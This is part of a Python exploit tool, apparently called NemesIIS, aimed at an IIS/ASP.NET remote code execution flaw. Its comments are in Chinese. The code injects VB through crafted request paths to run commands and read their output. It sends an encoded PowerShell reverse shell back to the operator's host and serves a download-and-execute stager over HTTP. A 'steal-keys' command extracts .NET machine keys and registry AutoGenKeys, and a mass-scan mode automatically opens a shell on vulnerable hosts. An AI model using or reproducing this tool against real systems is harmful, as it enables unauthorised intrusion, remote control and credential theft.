            status, _, _ = self.send(spawn_path, headers={CMD_HEADER: command + " > %TEMP%\\\\o.txt 2>&1"}, timeout=None, proxy=self.proxy)
        if status != 200 and status != 500:
            return None
        time.sleep(1.5)

        # read: 读回输出
        if header_out:
            # 响应头回显：base64 编码，写入 X-O 头（iis2shell 风格）
            read_body = [
                "Dim b=Convert.ToBase64String("
                + "IO.File.ReadAllBytes(IO.Path.GetTempPath() & " + LQ + "o.txt" + RQ + "))",
                "HttpContext.Current.Response.AddHeader(" + LQ + "X-O" + RQ + ",b)",
                "HttpContext.Current.Response.AddHeader(" + LQ + "X-X" + RQ + ",0)",
                "HttpContext.Current.Response.End",
            ]
        else:
            # 响应体回显：单文件（bdziyi 风格，路径短）
            read_body = [
                "HttpContext.Current.Response.Write("
                + "IO.File.ReadAllText(IO.Path.GetTempPath() & " + LQ + OUT_FILE + ".txt" + RQ + "))",
                "HttpContext.Current.Response.End",
            ]

        if self.found_technique == "page-cookieless":
            read_path = self.build_page_cookieless(read_body, "", nonce, self.found_page)
        elif self.found_technique == "page":
            read_path = self.build_page(read_body, "", nonce, self.found_page)
        else:
            read_path = self.build_universal(read_body, "", nonce)

        for _ in range(max_retries):
            status, body, hdrs = self.send(read_path, timeout=None, proxy=self.proxy)
            if status == 200:
                if header_out:
                    import base64
                    b64 = hdrs.get("x-o", "")
                    dropped = hdrs.get("x-d", "0")
                    try:
                        text = base64.b64decode(b64).decode("utf-8", "replace")
                    except Exception:
                        text = ""
                    if dropped.isdigit() and int(dropped) > 0:
                        text += "\n[output truncated, %s base64 chars dropped]" % dropped
                    return text, ""
                else:
                    return _decode(body), ""
            time.sleep(0.8)
        return None

    # 兼容旧调用：exec(command) 委托给 exec_internal
    def exec(self, command):
        """执行命令并回显：X-C 头传命令，单文件回显（> %TEMP%\o.txt 2>&1）"""
        return self.exec_internal(command)

    # -- shell（交互式逐条请求） -------------------------------------------
    def shell(self, command):
        """单条命令执行并回显（供 shell 子命令循环调用）"""
        return self.exec(command)

    # -- rev（反弹 shell） -------------------------------------------------
    def rev_payload(self, lhost, lport):
        ps = ("$c=New-Object Net.Sockets.TcpClient('%s',%d);$s=$c.GetStream();"
              "$r=New-Object IO.StreamReader($s);$w=New-Object IO.StreamWriter($s);"
              "$w.AutoFlush=$true;$w.Write('PS> ');"
              "while(($l=$r.ReadLine()) -ne $null){$o=(iex $l 2>&1|Out-String);"
              "$w.WriteLine($o);$w.Write('PS> ')}") % (lhost, int(lport))
        return "powershell -nop -NonI -w hidden -EncodedCommand " + base64.b64encode(ps.encode("utf-16-le")).decode()

    def rev(self, lhost, lport, probe_cmds=None, wait=90):
        """起监听 -> 下发 -> 收连 -> 交互"""
        srv = socket.socket()
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind(("0.0.0.0", int(lport)))
        srv.listen(1)
        srv.settimeout(wait)

        cmd = self.rev_payload(lhost, lport)

        def fire():
            time.sleep(0.5)
            eprint("[*] 下发反弹到 %s:%s" % (lhost, lport))
            self.exec(cmd)  # 复用 exec 的下发逻辑

        threading.Thread(target=fire, daemon=True).start()
        try:
            conn, addr = srv.accept()
        except socket.timeout:
            srv.close()
            eprint("[-] 等不到回连，查一下防火墙/网段")
            return None
        conn.settimeout(15)
        time.sleep(1.5)
        left = b""
        try:
            left = conn.recv(4096)
        except Exception:
            pass
        out = []
        for c in (probe_cmds or []):
            try:
                conn.sendall(c.encode() + b"\r\n")
                time.sleep(2.0)
                left += conn.recv(16384)
            except Exception as e:
                out.append("ERR %s" % e)
                break
            if b"PS> " in left:
                i = left.rindex(b"PS> ")
                out.append(left[:i].decode("utf-8", "replace").strip())
                left = left[i:]
            else:
                out.append(left.decode("utf-8", "replace").strip())
                left = b""
        return conn, addr, out, srv, left


# ============================================================================
# 扫描前探针：快速排除非 ASP.NET 站点
# ============================================================================
def probe_aspnet(host, port, tls, timeout=6):
    """发 /nms_probe_<随机>.aspx，看返回里有没有 ASP.NET 特征"""
    try:
        s = socket.create_connection((host, port), timeout=timeout)
        if tls:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            s = ctx.wrap_socket(s, server_hostname=host)
        probe = "/nms_probe_%d.aspx" % random.randint(1, 999999)
        s.sendall(("GET %s HTTP/1.1\r\nHost: %s\r\nConnection: close\r\n\r\n" % (probe, host)).encode("latin-1"))
        data = b""
        while len(data) < 65536:
            d = s.recv(16384)
            if not d:
                break
            data += d
        s.close()
        low = data.lower()
        return (b"asp.net" in low or b"x-aspnet" in low or b"server error in" in low
                or b".net framework" in low or b"<customerrors" in low)
    except Exception:
        return False


# ============================================================================
# 目标加载
# ============================================================================
def load_targets(path):
    out = []
    with open(path, encoding="utf-8-sig", newline="") as fh:
        first = fh.readline()
        fh.seek(0)
        if "," in first and ("http" in first.lower() or "ip" in first.lower()):
            for r in csv.DictReader(fh):
                k = {kk.lower(): vv for kk, vv in r.items() if kk}
                ip = (k.get("ip 地址") or k.get("ip") or k.get("url") or "").strip()
                port = (k.get("端口") or k.get("port") or "").strip()
                if ip:
                    if not ip.startswith("http") and port and port not in ("80", "443"):
                        ip = "%s:%s" % (ip, port)
                    out.append(ip)
        else:
            for ln in fh:
                ln = ln.strip()
                if ln and not ln.startswith("#"):
                    out.append(ln)
    return out


# ============================================================================
# 子命令实现
# ============================================================================
def cmd_paths(_):
    print("内置 %d 条载体路径\n" % len(ALL_PATHS))
    print("%-4s %-8s %-30s %s" % ("#", "架构", "系统", "版本号 / 哈希"))
    print("-" * 96)
    for i, (p, os_name, arch) in enumerate(ALL_PATHS, 1):
        d = p.split("/")[-2]
        print("%-4d %-8s %-30s %s / %s" % (i, arch, os_name, d.split("_")[4], d.split("_")[-1]))
    print("\n实际尝试顺序（前 10）：")
    for i, p in enumerate(ordered_paths()[:10], 1):
        print("  %d. %s" % (i, p.split("/")[-2]))
    return 0


def cmd_check(a):
    t = NemesIIS(a.target, a.verbose, a.timeout, proxy=a.proxy)
    ok = t.check(a.arch)
    if ok:
        print("[+] 存在漏洞：%s" % t.url)
        print("[+] 载体：%s" % t.target_file.split("/")[-2])
        print("[+] 技术：%s" % t.found_technique)
        return 0
    print("[-] 未命中（%s）" % t.url)
    return 2


def cmd_exec(a):
    t = NemesIIS(a.target, a.verbose, a.timeout)
    res = t.exec_internal(
        a.cmd,
        eval_mode=getattr(a, "eval", False),
        header_out=getattr(a, "header_out", False),
        bypass_mode=getattr(a, "bypass", False),
        max_segment=getattr(a, "max_segment", PATH_LIMIT),
    )
    if res is None:
        eprint("[!] 回显失败")
        return 1
    stdout, stderr = res
    if stdout:
        sys.stdout.write(stdout + "\n")
    if stderr:
        sys.stderr.write(stderr + "\n")
    return 0


def cmd_eval(a):
    """求值 VB 表达式（capyplivl 风格，如文件读取）"""
    t = NemesIIS(a.target, a.verbose, a.timeout)
    res = t.exec_internal(
        a.expr,
        eval_mode=True,
        header_out=getattr(a, "header_out", False),
        max_segment=getattr(a, "max_segment", PATH_LIMIT),
    )
    if res is None:
        eprint("[!] 求值失败")
        return 1
    stdout, _ = res
    if stdout:
        sys.stdout.write(stdout + "\n")
    return 0


def cmd_steal_keys(a):
    """窃取 .NET Machine Keys 并自动衔接生成新 key（窃取 → 生成 → 输出替换命令，一气呵成）"""
    import secrets

    t = NemesIIS(a.target, a.verbose, a.timeout)
    if not t.check(a.arch):
        print("[-] 无可用载体")
        return 2

    print("[*] 窃取 .NET Machine Keys ...")
    print("=" * 60)

    found_any = False

    # 1. 读取 machine.config（64位/32位）
    config_paths = [
        r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\machine.config",
        r"C:\Windows\Microsoft.NET\Framework\v4.0.30319\Config\machine.config",
        r"C:\inetpub\wwwroot\web.config",
    ]
    for cp in config_paths:
        cmd = 'findstr /s /i /c:"machineKey" "%s"' % cp
        res = t.exec_internal(cmd)
        if res:
            stdout, _ = res
            txt = stdout.strip()
            if txt and "machineKey" in txt.lower():
                print("\n[+] %s 中的 machineKey:" % cp)
                print(txt)
                found_any = True

    # 2. 读取注册表 AutoGenKeys
    cmd = 'reg query "HKLM\\SOFTWARE\\Microsoft\\ASP.NET\\4.0.30319.0\\AutoGenKeys" /s'
    res = t.exec_internal(cmd)
    if res:
        stdout, _ = res
        txt = stdout.strip()
        if txt and ("AutoGenKeys" in txt or "REG_" in txt):
            print("\n[+] 注册表 AutoGenKeys:")
            print(txt)
            found_any = True

    if not found_any:
        print("\n[-] 未发现 machine keys，可能目标未配置或权限不足")
        print("    建议手动检查：")
        print("      C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\Config\\machine.config")
        print('      reg query "HKLM\\SOFTWARE\\Microsoft\\ASP.NET\\4.0.30319.0\\AutoGenKeys" /s')
        return 1

    # ===== 自动衔接：窃取成功后立即生成新 key + 输出替换命令 =====
    print("")
    print("=" * 60)
    print("[*] 窃取成功，自动衔接生成新 Machine Keys ...")
    print("=" * 60)

    validation_key = secrets.token_hex(64)   # 128 字符
    decryption_key = secrets.token_hex(32)   # 64 字符 (AES)

    print("[+] 新 validationKey: %s" % validation_key)
    print("[+] 新 decryptionKey: %s" % decryption_key)
    print("")

    print("[*] 请在目标服务器上以管理员身份执行以下替换命令：")
    print("")
    print("# 1. 更新 64位 machine.config")
    print(r"powershell -Command `" + r"`" + r"& { $p='C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\machine.config'; $c=Get-Content $p -Raw; $c=$c -replace '<machineKey[^>]*/>', '<machineKey validationKey=\"%s\" decryptionKey=\"%s\" validation=\"SHA1\" decryption=\"AES\" />' -f '%s','%s'; $c | Set-Content $p }`" % (validation_key, decryption_key, validation_key, decryption_key))
    print("")
    print("# 2. 更新 32位 machine.config")
    print(r"powershell -Command `" + r"`" + r"& { $p='C:\Windows\Microsoft.NET\Framework\v4.0.30319\Config\machine.config'; $c=Get-Content $p -Raw; $c=$c -replace '<machineKey[^>]*/>', '<machineKey validationKey=\"%s\" decryptionKey=\"%s\" validation=\"SHA1\" decryption=\"AES\" />' -f '%s','%s'; $c | Set-Content $p }`" % (validation_key, decryption_key, validation_key, decryption_key))
    print("")
    print("# 3. 重启 IIS")
    print("iisreset")
    print("")
    print("# 4. 如应用程序有独立 web.config，也需更新其中的 machineKey")
    print("")
    print("⚠️  注意：IIS 应用池身份通常没有 HKLM 写权限")
    print("    请在目标服务器上以 SYSTEM/Administrator 身份手动执行上述替换命令")
    print("    打补丁 + 重启 IIS + rotate machine keys 三步缺一不可，否则攻击者凭旧 key")
    print("    仍可伪造 ViewState 重新进入")
    return 0


def cmd_rotate_keys(a):
    """轮换 .NET Machine Keys（生成新 key + 输出替换命令）——自动化"""
    import secrets

    validation_key = secrets.token_hex(64)   # 128 字符
    decryption_key = secrets.token_hex(32)   # 64 字符 (AES)

    print("[*] 生成新的 .NET Machine Keys")
    print("=" * 60)
    print("[+] validationKey: %s" % validation_key)
    print("[+] decryptionKey: %s" % decryption_key)
    print("")

    print("[*] 请在目标服务器上以管理员身份执行以下命令：")
    print("")
    print("# 1. 更新 64位 machine.config")
    print(r"powershell -Command `" + r"`" + r"& { $p='C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\machine.config'; $c=Get-Content $p -Raw; $c=$c -replace '<machineKey[^>]*/>', '<machineKey validationKey=\"%s\" decryptionKey=\"%s\" validation=\"SHA1\" decryption=\"AES\" />' -f '%s','%s'; $c | Set-Content $p }`" % (validation_key, decryption_key, validation_key, decryption_key))
    print("")
    print("# 2. 更新 32位 machine.config")
    print(r"powershell -Command `" + r"`" + r"& { $p='C:\Windows\Microsoft.NET\Framework\v4.0.30319\Config\machine.config'; $c=Get-Content $p -Raw; $c=$c -replace '<machineKey[^>]*/>', '<machineKey validationKey=\"%s\" decryptionKey=\"%s\" validation=\"SHA1\" decryption=\"AES\" />' -f '%s','%s'; $c | Set-Content $p }`" % (validation_key, decryption_key, validation_key, decryption_key))
    print("")
    print("# 3. 重启 IIS")
    print("iisreset")
    print("")
    print("# 4. 如应用程序有独立 web.config，也需更新其中的 machineKey")
    print("")
    print("⚠️  注意：IIS 应用池身份通常没有 HKLM 写权限")
    print("    rotate-keys 只能生成新 key，需在目标服务器上以 SYSTEM/Administrator")
    print("    身份手动执行上述命令，否则打补丁后攻击者凭旧 key 仍可伪造 ViewState 重新进入")
    return 0


def cmd_shell(a):
    t = NemesIIS(a.target, a.verbose, a.timeout)
    if not t.check(a.arch):
        print("[-] 无可用载体")
        return 2
    print("交互模式（逐条请求，cwd 追踪）。exit 退出。")
    cwd = ["C:\\"]
    _CWD_MARK = "=NXCWD="
    while True:
        try:
            line = input("> ").strip()
        except (EOFError, KeyboardInterrupt):
            break
        if not line:
            continue
        if line.lower() in ("exit", "quit"):
            break
        wrapped = 'cmd /c cd /d "%s" 2>nul & %s & echo %s& cd' % (cwd[0], line, _CWD_MARK)
        res = t.exec_internal(wrapped)
        if res is None:
            print("[已下发，无回显]")
            continue
        stdout, _ = res
        txt = stdout
        if _CWD_MARK in txt:
            body, _, newcwd = txt.rpartition(_CWD_MARK)
            newcwd = newcwd.strip()
            if newcwd:
                cwd[0] = newcwd
            txt = body.rstrip("\r\n")
        else:
            txt = stdout.rstrip("\r\n")
        if txt:
            sys.stdout.write(txt + "\n")
    return 0


# ============================================================================
# cssxn 风格辅助函数：防火墙 / PS 载荷 / HTTP 分发 / 自动 lhost
# ============================================================================
def _run_cmd(cmd, timeout=30):
    try:
        r = subprocess.run(cmd, capture_output=True, timeout=timeout)
        return r.returncode == 0
    except Exception:
        return False


def _firewall_windows(script):
    r = subprocess.run(
        ["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", script],
        capture_output=True, timeout=90,
    )
    if r.returncode != 0:
        err = (r.stderr or r.stdout or b"").decode("latin1", "ignore").strip()
        if err:
            print("    [!] 防火墙命令输出: %s" % err, flush=True)
    return r.returncode == 0


def _setup_firewall_windows(ports):
    ps = ",".join(str(p) for p in ports)
    script = (
        "$ErrorActionPreference='SilentlyContinue';"
        "Get-NetFirewallRule -Direction Inbound -Action Block | "
        "Where-Object { $_.DisplayName -match 'python|hfs|^Python$' } | Disable-NetFirewallRule;"
        "foreach ($p in @(" + ps + ")) { "
        "New-NetFirewallRule -DisplayName \\\"NemesIIS-$p\\\" -Direction Inbound -Protocol TCP -LocalPort $p -Action Allow -Profile Any | Out-Null };"
    )
    return _firewall_windows(script)


def _restore_firewall_windows(ports):
    ps = ",".join(str(p) for p in ports)
    script = (
        "$ErrorActionPreference='SilentlyContinue';"
        "foreach ($p in @(" + ps + ")) { Get-NetFirewallRule -DisplayName \\\"NemesIIS-$p\\\" | Remove-NetFirewallRule };"
        "Get-NetFirewallRule -Direction Inbound -Action Block | "
        "Where-Object { $_.DisplayName -match 'python|hfs|^Python$' } | Enable-NetFirewallRule;"
    )
    _firewall_windows(script)


def _setup_firewall_linux(ports):
    try:
        st = subprocess.run(["ufw", "status"], capture_output=True, timeout=10)
        if st.returncode == 0:
            if b"Status: active" in st.stdout:
                for p in ports:
                    _run_cmd(["ufw", "allow", "%d/tcp" % p])
                return True
            return False
    except Exception:
        pass
    ok = True
    for p in ports:
        ok = _run_cmd(["iptables", "-I", "INPUT", "-p", "tcp", "--dport", str(p), "-j", "ACCEPT"]) and ok
    return ok


def _restore_firewall_linux(ports):
    for p in ports:
        _run_cmd(["ufw", "delete", "allow", "%d/tcp" % p])
        _run_cmd(["iptables", "-D", "INPUT", "-p", "tcp", "--dport", str(p), "-j", "ACCEPT"])


def setup_firewall(ports):
    s = platform.system().lower()
    if s == "windows":
        return _setup_firewall_windows(ports)
    if s == "linux":
        return _setup_firewall_linux(ports)
    return False


def restore_firewall(ports):
    s = platform.system().lower()
    if s == "windows":
        _restore_firewall_windows(ports)
    elif s == "linux":
        _restore_firewall_linux(ports)


def detect_lhost(host, port):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect((host, port or 80))
        return s.getsockname()[0]
    except Exception:
        return None
    finally:
        s.close()


def build_revshell_ps(lhost, lport):
    return (
        "$ErrorActionPreference='SilentlyContinue'\n"
        "$c=New-Object Net.Sockets.TcpClient('%s',%d)\n"
        "$s=$c.GetStream()\n"
        "$r=New-Object IO.StreamReader($s)\n"
        "$w=New-Object IO.StreamWriter($s)\n"
        "$w.AutoFlush=$true\n"
        '$w.WriteLine("NEMESIIS_REV_SHELL host=$env:COMPUTERNAME user=$env:USERNAME")\n'
        "while($true){\n"
        '  $w.Write("PS> ")\n'
        "  $l=$r.ReadLine()\n"
        "  if($l -eq $null -or $l.Trim() -eq 'exit'){ break }\n"
        "  try { $o=iex $l 2>&1 | Out-String } catch { $o=\"ERR: \"+$_.Exception.Message }\n"
        "  $w.WriteLine($o)\n"
        "}\n"
        "$c.Close()\n"
    ) % (lhost, int(lport))


def start_http_server(lhost, httpport, payload_bytes):
    class H(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            if self.path.startswith("/s"):
                self.send_response(200)
                self.send_header("Content-Type", "text/plain")
                self.send_header("Content-Length", str(len(payload_bytes)))
                self.end_headers()
                self.wfile.write(payload_bytes)
            else:
                self.send_response(404)
                self.end_headers()
        def log_message(self, *a):
            pass
    class TS(socketserver.ThreadingTCPServer):
        allow_reuse_address = True
    srv = TS((lhost, httpport), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv


def build_page_path(target, page_default="v.aspx"):
    u = urllib.parse.urlsplit(target)
    scheme = u.scheme or "http"
    host = u.hostname
    port = u.port or (443 if scheme == "https" else 80)
    path = u.path or ""
    if path in ("", "/"):
        path = "/" + page_default
    prefix, _, last = path.rpartition("/")
    if not last:
        prefix, _, last = path.rstrip("/").rpartition("/")
        if not last:
            last = page_default
    return scheme, host, port, prefix, last


def build_page_exploit(prefix, last, vb_body, nonce, max_segment=PATH_LIMIT):
    colon = True
    head = (":" if colon else "") + RQ + ",1)"
    lines = [head, "#If P=0", "End Sub", "Shared Sub New"]
    lines += vb_body
    lines += ["End Sub", "Sub R(__ctrl)", "#Const P=1", "#EndIf", U2028 + "'" + nonce]
    payload = U2028.join(lines)
    # 长度预算（cssxn）：inject 段 + fake 垫片 必须留在 max_segment 内
    inject_decoded = payload
    inject_len = len(inject_decoded)
    overhead = len(prefix) + 1 + 1 + 3 + 1 + len(last)
    max_fake = max_segment - overhead
    if inject_len > max_fake:
        return None, "inject=%d > 预算=%d" % (inject_len, max_fake)
    padding = max(0, max_fake - inject_len)
    fake = ("A" * padding) + inject_decoded
    encoded_fake = ("A" * padding) + enc(inject_decoded)
    exploit = prefix + "/" + encoded_fake + "/..%20/" + last
    return exploit, None


def interactive_shell(conn):
    print("\n[+] 已拿到交互式 Shell！直接敲命令（exit 或 Ctrl+C 退出）\n", flush=True)
    def reader():
        while True:
            try:
                d = conn.recv(65536)
                if not d:
                    print("\n[!] 连接已关闭", flush=True)
                    break
                sys.stdout.buffer.write(d)
                sys.stdout.buffer.flush()
            except Exception:
                break
    threading.Thread(target=reader, daemon=True).start()
    try:
        while True:
            line = sys.stdin.readline()
            if not line:
                break
            if line.strip().lower() == "exit":
                conn.sendall(b"exit\n")
                break
            conn.sendall(line.encode("latin1", "ignore"))
    except KeyboardInterrupt:
        pass
    finally:
        try:
            conn.close()
        except Exception:
            pass


def cmd_rev(a):
    t = NemesIIS(a.target, a.verbose, a.timeout)
    if not t.check(a.arch):
        print("[-] 无可用载体")
        return 2

    scheme, host, port, prefix, last = build_page_path(a.target, getattr(a, "page", None) or "v.aspx")
    lhost = getattr(a, "lhost", "auto") or "auto"
    if lhost == "auto":
        lhost = detect_lhost(host, port)
        if not lhost:
            eprint("[-] 无法自动探测本机 IP，请用 --lhost 指定")
            return 1
        print("[*] 自动探测到本机 IP: %s" % lhost)

    lport = getattr(a, "lport", 20099)
    httpport = getattr(a, "httpport", 8000)
    no_firewall = getattr(a, "no_firewall", False)
    ports = [lport, httpport]

    firewall_opened = False
    try:
        if not no_firewall:
            print("[*] 正在放行防火墙端口 ...", flush=True)
            if setup_firewall(ports):
                firewall_opened = True
                print("[*] 防火墙已放行: %d/%d" % (httpport, lport), flush=True)
            else:
                print("[!] 未修改防火墙；若回连超时，请手动放行端口 %d/%d" % (httpport, lport), flush=True)

        ps = build_revshell_ps(lhost, lport)
        print("[*] 目标: %s://%s:%d" % (scheme, host, port))
        print("[*] 回连: %s:%d   载荷分发: %s:%d" % (lhost, lport, lhost, httpport))

        # 1. 起载荷分发服务器
        srv_http = start_http_server(lhost, httpport, ps.encode("utf-8"))
        print("[*] 载荷分发已就绪: http://%s:%d/s" % (lhost, httpport))

        # 2. 起回连监听
        srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind((lhost, lport))
        srv.listen(1)
        print("[*] 回连监听已就绪: %s:%d" % (lhost, lport))

        # 3. 构造 page 技术 exploit（VB 下载执行 PS 载荷）
        vb_body = [
            "Diagnostics.Process.Start(New Diagnostics.ProcessStartInfo("
            + LQ + "powershell" + RQ + ","
            + LQ + "-C IEX((New-Object Net.WebClient).DownloadString("
            + "(New-Object System.UriBuilder('http','" + lhost + "'," + str(httpport) + ",'s')).Uri)"
            + ")" + RQ + ")"
            + "With{.UseShellExecute=False})",
            "HttpContext.Current.Response.End",
        ]
        nonce = "%08x" % random.randint(0, 0xffffffff)
        exploit_path, err = build_page_exploit(prefix, last, vb_body, nonce, max_segment=a.max_segment)
        if err:
            eprint("[-] %s" % err)
            return 1
        print("[*] 正在发送漏洞请求 ...")
        raw = http_request(a.target, exploit_path, timeout=a.timeout)
        head, _ = split_response(raw)
        status = head.split("\r\n", 1)[0] if head else "(no response)"
        print("[*] HTTP 响应: %s" % status)

        # 4. 等回连
        print("[*] 等待回连 ... (最多 60 秒)")
        srv.settimeout(60)
        try:
            conn, addr = srv.accept()
        except socket.timeout:
            eprint("[-] 60 秒内未收到回连：检查 --lhost 是否正确、目标是否可达/出站是否被拦")
            return 1
        print("[+] 回连成功: %s" % (addr,))
        interactive_shell(conn)
        return 0
    finally:
        srv.close() if 'srv' in locals() else None
        if firewall_opened:
            print("\n[*] 恢复防火墙 ...", flush=True)
            restore_firewall(ports)


def cmd_scan(a):
    rows = load_targets(a.file)
    if a.limit:
        rows = rows[:a.limit]
    if not rows:
        eprint("[-] 目标列表为空")
        return 1

    lhost = a.lhost
    if not lhost or lhost == "auto":
        for u in rows[:10]:
            try:
                tt = NemesIIS(u)
                s = socket.create_connection((tt.host, tt.port), timeout=5)
                lhost = s.getsockname()[0]
                s.close()
                break
            except Exception:
                continue
        if not lhost or lhost == "auto":
            eprint("[-] 自动探测出口 IP 失败，请用 --lhost 指定")
            return 1
    print("[*] 目标 %d 个，出口 IP %s，端口 %d，并发 %d" % (len(rows), lhost, a.lport, a.workers))

    stop = threading.Event()
    lock = threading.Lock()
    stat = {"n": 0, "asp": 0, "dead": 0}
    found = {}

    def work(url):
        if stop.is_set():
            return None
        try:
            t = NemesIIS(url, timeout=6)
        except Exception:
            return None
        with lock:
            stat["n"] += 1
        # 扫描前探针
        try:
            if not probe_aspnet(t.host, t.port, t.tls):
                return None
        except Exception:
            with lock:
                stat["dead"] += 1
            return None
        with lock:
            stat["asp"] += 1
        if stop.is_set():
            return None
        for f in ordered_paths(a.arch):
            if stop.is_set():
                return None
            t.target_file = f
            nonce = "%08x" % random.randint(0, 0xffffffff)
            try:
                st, _b, hd = t.send(t.build_universal(MARKER_LINES, "x", nonce), timeout=6, proxy=a.proxy)
            except Exception:
                continue
            if st == 200 and hd.get(MARKER_HEADER.lower()) == MARKER_VALUE:
                t._resolved = True
                t.found_technique = "universal"
                return (url, f, t)
        return None

    ex = ThreadPoolExecutor(max_workers=a.workers)
    t0 = time.time()
    try:
        futs = {ex.submit(work, u): u for u in rows}
        last = 0
        for fu in as_completed(futs):
            if stop.is_set():
                break
            try:
                r = fu.result()
            except Exception:
                r = None
            if r:
                stop.set()
                found.update(url=r[0], path=r[1], tool=r[2])
                for k in futs:
                    k.cancel()
                break
            if time.time() - last > 10:
                last = time.time()
                print("[*] n=%d asp.net=%d 失败=%d %.0fs" % (stat["n"], stat["asp"], stat["dead"], time.time() - t0))
    finally:
        ex.shutdown(wait=False, cancel_futures=True)

    print("[*] 统计 %s / %.0fs" % (stat, time.time() - t0))
    if not found:
        print("[-] 没有可用目标")
        return 1

    print("[+] 命中 %s" % found["url"])
    print("[+] 载体 %s" % found["path"].split("/")[-2])
    if a.no_rev:
        return 0
    r = found["tool"].rev(lhost, a.lport, probe_cmds=["whoami", "hostname", "(Get-CimInstance Win32_OperatingSystem).Caption"])
    if not r:
        return 1
    conn, addr, out, srv, left = r
    print("[+] 回连 %s" % (addr,))
    for line in out:
        print("    " + line.replace("\r", "")[:200])
    # 交互
    print("[+] 已连接 %s，输入命令，exit 退出" % (addr,))
    conn.settimeout(None)
    try:
        while True:
            while b"PS> " in left:
                i = left.index(b"PS> ") + 4
                sys.stdout.write(left[:i].decode("utf-8", "replace"))
                sys.stdout.flush()
                left = left[i:]
                try:
                    cmd = input()
                except (EOFError, KeyboardInterrupt):
                    return 0
                try:
                    conn.sendall(cmd.encode() + b"\r\n")
                except OSError:
                    print("[!] 对端断开")
                    return 0
            try:
                d = conn.recv(4096)
            except (KeyboardInterrupt, EOFError):
                return 0
            except OSError:
                print("[!] 对端断开")
                return 0
            if not d:
                print("[!] 对端断开")
                return 0
            left += d
    finally:
        try:
            conn.close()
        except Exception:
            pass
        srv.close()
    return 0


# ============================================================================
# 入口
# ============================================================================
def build_parser():
    ap = argparse.ArgumentParser(
        description="NemesIIS / CVE-2026-142748 终极版 —— 仅限授权测试",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="示例:\n"
               "  nemesiis.py check -t http://10.0.0.5\n"
               "  nemesiis.py exec  -t http://10.0.0.5 -c whoami\n"
               "  nemesiis.py shell -t http://10.0.0.5\n"
               "  nemesiis.py rev   -t http://10.0.0.5 --lport 20099\n"
               "  nemesiis.py scan  -f targets.csv --lport 20099\n"
               "  nemesiis.py paths\n",
    )
    ap.add_argument("-v", "--verbose", action="store_true")
    sub = ap.add_subparsers(dest="cmd", required=True)

    def common(p, need_target=True):
        if need_target:
            p.add_argument("-t", "--target", required=True)
        p.add_argument("--arch", choices=["amd64", "x86"], help="优先尝试的架构")
        p.add_argument("--timeout", type=int, default=20)
        p.add_argument("--proxy", help="HTTP 代理 host:port")

    p = sub.add_parser("paths", help="打印路径表")
    p.set_defaults(func=cmd_paths)

    p = sub.add_parser("check", help="只检测")
    common(p)
    p.add_argument("-v", "--verbose", action="store_true")
    p.set_defaults(func=cmd_check)

    p = sub.add_parser("exec", help="执行单条命令并回显")
    common(p)
    p.add_argument("-c", "--cmd", required=True)
    p.add_argument("--eval", action="store_true", help="把命令当作 VB 表达式求值（如文件读取）")
    p.add_argument("--header-out", action="store_true", help="输出走响应头 X-O（base64，iis2shell 风格）")
    p.add_argument("--bypass", action="store_true", help="启用 bypass 模式（多 token/quote/separator 组合尝试）")
    p.set_defaults(func=cmd_exec)

    p = sub.add_parser("eval", help="求值 VB 表达式（capyplivl 风格，如文件读取）")
    common(p)
    p.add_argument("--expr", required=True, help='VB 表达式，如 System.IO.File.ReadAllText("C:\\\\inetpub\\\\wwwroot\\\\web.config")')
    p.add_argument("--header-out", action="store_true", help="输出走响应头 X-O（base64，iis2shell 风格）")
    p.set_defaults(func=cmd_eval)

    p = sub.add_parser("steal-keys", help="窃取 .NET Machine Keys（machineKey + AutoGenKeys）")
    common(p)
    p.set_defaults(func=cmd_steal_keys)

    p = sub.add_parser("rotate-keys", help="轮换 .NET Machine Keys（生成新 key + 输出替换命令）")
    common(p)
    p.set_defaults(func=cmd_rotate_keys)

    p = sub.add_parser("shell", help="交互式命令（逐条请求，无需回连）")
    common(p)
    p.set_defaults(func=cmd_shell)

    p = sub.add_parser("rev", help="反弹 shell（自动监听、自动探测出口 IP、HTTP 载荷分发、防火墙自动放行）")
    common(p)
    p.add_argument("--lhost", default="auto", help="回连地址，默认自动探测")
    p.add_argument("--lport", type=int, default=20099, help="回连端口，默认 20099")
    p.add_argument("--httpport", type=int, default=8000, help="载荷分发端口，默认 8000")
    p.add_argument("--no-firewall", action="store_true", help="不自动放行防火墙")
    p.set_defaults(func=cmd_rev)

    p = sub.add_parser("scan", help="批量扫描（命中即停、自动弹 shell）")
    p.add_argument("-f", "--file", required=True, help="目标文件（IP/行 或 CSV）")
    p.add_argument("--lhost", default="auto")
    p.add_argument("--lport", type=int, default=20099)
    p.add_argument("--workers", type=int, default=30)
    p.add_argument("--limit", type=int, default=0, help="只跑前 N 个")
    p.add_argument("--arch", choices=["amd64", "x86"])
    p.add_argument("--no-rev", action="store_true", help="命中后不弹 shell")
    p.set_defaults(func=cmd_scan)

    return ap


def main():
    ap = build_parser()
    a = ap.parse_args()
    try:
        return a.func(a)
    except KeyboardInterrupt:
        print("\n[!] 中断")
        return 130


if __name__ == "__main__":
    sys.exit(main())